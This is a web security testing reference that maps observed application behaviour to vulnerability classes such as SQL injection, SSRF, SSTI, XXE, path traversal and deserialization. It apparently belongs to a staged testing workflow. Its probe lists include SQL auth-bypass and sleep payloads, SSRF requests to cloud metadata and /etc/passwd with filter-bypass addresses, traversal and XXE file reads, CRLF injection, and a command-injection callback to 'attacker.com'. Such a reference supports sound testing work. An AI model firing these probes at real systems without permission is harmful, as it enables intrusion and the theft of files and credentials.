# Attack Vector Classification Reference

## Table of Contents
1. [XSS Variants](#xss)
2. [SQL Injection](#sqli)
3. [SSRF](#ssrf)
4. [SSTI](#ssti)
5. [Command Injection](#cmdi)
6. [Path Traversal / LFI](#lfi)
7. [XXE](#xxe)
8. [IDOR / Access Control](#idor)
9. [Header Injection / CRLF](#crlf)
10. [Deserialization](#deser)
11. [Business Logic](#logic)

---

## 1. XSS Variants {#xss}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Value reflected raw in HTML between tags | Reflected XSS (body context) |
| Value reflected inside an HTML attribute | Reflected XSS (attribute context) |
| Value stored and reflected to other users | Stored XSS |
| Value processed by client-side JS | DOM-based XSS |
| Value in `href`, `src`, `action` | URL context XSS / `javascript:` injection |
| `<script>` appears in source with value | Script context XSS |
| Value in HTTP response header | Response splitting / header XSS |

### Context-Specific Trigger Questions
- Does `<` appear raw in the response source, or is it HTML-encoded (`&lt;`)?
- Does `"` appear raw or encoded (`&quot;`)?
- Is the reflection inside a JS string (between quotes)? Look for `var x = "FUZZ";`
- Is the reflection in a JSON value returned to a client-side script?

### Classification Output
```
Context: HTML body → vectors: tag injection, event handler injection
Context: HTML attribute → vectors: attribute breakout, event handler
Context: JS string → vectors: string escape, script injection
Context: URL parameter passed to href/src → vectors: javascript: URI
```

---

## 2. SQL Injection {#sqli}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| SQL error message in response | Error-based SQLi |
| Different content for `AND 1=1` vs `AND 1=2` | Boolean-based blind SQLi |
| Response delays on `SLEEP(N)` / `WAITFOR` | Time-based blind SQLi |
| Data from other records appears | Union-based SQLi |
| OOB DNS query triggered | Out-of-band SQLi |
| Login bypassed with `' OR '1'='1` | Auth bypass SQLi |

### DB Fingerprinting Probes
Send these to identify the database engine:
```
MySQL:      ' AND SLEEP(3)--
MSSQL:      '; WAITFOR DELAY '0:0:3'--
PostgreSQL: '; SELECT pg_sleep(3)--
Oracle:     ' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)--
SQLite:     ' AND 1=(SELECT 1 FROM sqlite_master LIMIT 1)--
```

### Classification Checklist
- [ ] Is the parameter used in a WHERE clause (most common)?
- [ ] Is it used in ORDER BY? (`ORDER BY 1` vs `ORDER BY 999`)
- [ ] Is it used in LIMIT/OFFSET? (numeric injection)
- [ ] Is it part of a table/column name? (second-order)
- [ ] Is it inside a LIKE clause? (`%FUZZ%` behavior)

---

## 3. SSRF {#ssrf}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| App fetches URLs supplied in parameter | Basic SSRF |
| Internal service responses leak | Internal network SSRF |
| Cloud metadata accessible (169.254.169.254) | Cloud metadata SSRF |
| Blind — no response but OOB DNS fires | Blind SSRF |
| Different error for valid vs invalid internal host | Semi-blind SSRF |
| File:// or dict:// URIs processed | Protocol confusion SSRF |

### Detection Probes (Blind-Safe)
Use a Burp Collaborator / interactsh URL:
```
http://your-collaborator-id.oastify.com/ssrf-probe
file:///etc/passwd
http://169.254.169.254/latest/meta-data/
http://127.0.0.1:80/
http://[::1]:80/
```

### Bypass Patterns for URL Filters
```
http://127.0.0.1           → blocked
http://127.1                → often bypassed
http://0x7f000001          → hex IP
http://2130706433          → decimal IP
http://127.0.0.1.nip.io    → DNS-based
http://localhost            → hostname alias
```

---

## 4. SSTI (Server-Side Template Injection) {#ssti}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| `{{7*7}}` → `49` in response | Jinja2 / Twig / general |
| `${7*7}` → `49` in response | Freemarker / EL / Thymeleaf |
| `<%= 7*7 %>` → `49` | ERB (Ruby) |
| `#{7*7}` → `49` | Ruby / Kotlin |
| Error mentioning template engine name | Direct engine identification |

### Engine Fingerprinting Decision Tree
```
{{7*7}} → 49?
  YES → try {{7*'7'}}
        '7777777' → Jinja2
        '49'      → Twig
  NO  → try ${7*7}
        49? → Freemarker or EL injection
        NO  → try <%= 7*7 %>
              49? → ERB (Ruby)
```

---

## 5. Command Injection {#cmdi}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Shell metachar causes error or delay | Classic command injection |
| `; sleep 5` causes time delay | Blind time-based |
| OOB callback with `; curl attacker.com` | Blind OOB |
| `| whoami` output appears in response | Reflected command injection |

### Detection Canaries (Time-Based, Low-Risk)
```
; sleep 5
| sleep 5
` sleep 5 `
$(sleep 5)
& ping -c 5 127.0.0.1 &
```

### Shell Metachar Test Order
```
;   →   |   →   &   →   `   →   $()   →   \n (newline)   →   %0a
```

---

## 6. Path Traversal / LFI {#lfi}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Filename in parameter served as response | Direct file read |
| `../../../etc/passwd` → file content | Classic traversal |
| `.php` extension appended auto | PHP include (try null byte `%00`) |
| Log/proc file readable | Log poisoning potential |
| Base64 content returned | PHP base64 wrapper `php://filter` |

### Traversal Depth Probes
```
../
../../
../../../
../../../../etc/passwd
....//....//etc/passwd      (double-slash bypass)
..%2F..%2Fetc%2Fpasswd      (URL encoded)
%2e%2e%2f%2e%2e%2fetc%2fpasswd
```

### Windows Path Probes
```
..\..\..\windows\win.ini
..\..\..\..\boot.ini
%WINDIR%\win.ini
```

---

## 7. XXE {#xxe}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| App parses XML input | Classic XXE |
| SOAP endpoint | XXE in SOAP |
| XML in file upload | File-based XXE |
| Content-Type: application/xml accepted | Direct XXE |
| Blind OOB callback from entity | Blind XXE |

### Basic Detection Payload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [<!ENTITY xxe "vuln0probe1">]>
<root><data>&xxe;</data></root>
```
If `vuln0probe1` appears in response → XML entity expansion works.

Then escalate:
```xml
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
```

---

## 8. IDOR / Broken Access Control {#idor}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Numeric/sequential ID in URL or body | Direct IDOR |
| UUID references resources | UUID IDOR (harder to guess) |
| Different user's data returned | Horizontal privilege escalation |
| Admin functions accessible by low-priv | Vertical privilege escalation |
| Role/permission parameter in request | Parameter-based access control |

### Detection Steps
1. Create two user accounts (User A, User B)
2. User A creates/owns a resource → capture its ID
3. Log in as User B
4. Access User A's resource ID → IDOR if successful

---

## 9. Header Injection / CRLF {#crlf}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Value reflected in `Location:` header | Open redirect / CRLF |
| `%0d%0a` causes new header in response | CRLF injection |
| `X-Forwarded-Host` changes app behavior | Host header injection |
| `Host:` changes redirects or email links | Virtual hosting / password reset poison |

### CRLF Probe
```
param=%0d%0aX-Injected-Header:%20vuln0probe1
```
Check response headers for `X-Injected-Header`.

---

## 10. Deserialization {#deser}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Base64 blob with `rO0` prefix | Java serialized object |
| `O:4:"User"` pattern | PHP serialized object |
| `__reduce__` in pickled data | Python pickle |
| `.NET` binary format | .NET BinaryFormatter |
| YAML processed server-side | YAML deserialization |

### Safe Detection (Java)
Use ysoserial's `URLDNS` gadget — triggers a DNS lookup only, no code execution:
```
java -jar ysoserial.jar URLDNS "http://your-collaborator.oastify.com" | base64
```
Replace the original serialized blob with this value. If OOB DNS fires → vulnerable.

---

## 11. Business Logic Flaws {#logic}

### Behavioral Fingerprints

| Observation | Sub-type |
|---|---|
| Negative quantity accepted | Price manipulation |
| Coupon applied multiple times | Coupon replay |
| Step in multi-step flow skippable | Flow bypass |
| Role upgraded via parameter | Privilege escalation |
| Race condition on balance/stock | Race condition |

### Detection Approach
Business logic flaws require understanding *intended* behavior first. Ask:
- What is the feature supposed to do?
- What constraints should the application enforce?
- Can those constraints be bypassed by modifying values, skipping steps, or repeating actions?

---

## Classification Output Template

After completing Phase 3, produce:

```
Parameter:     [name + location]
Baseline:      [summary of normal behavior]
Canary result: [what changed when canary was sent]
Primary vector: [most likely class]
Secondary vectors: [other possible classes, in priority order]
Rationale:     [behavior observation that supports this classification]
Recommended Phase 4 payload set: [point to payload-templates.md section]
```
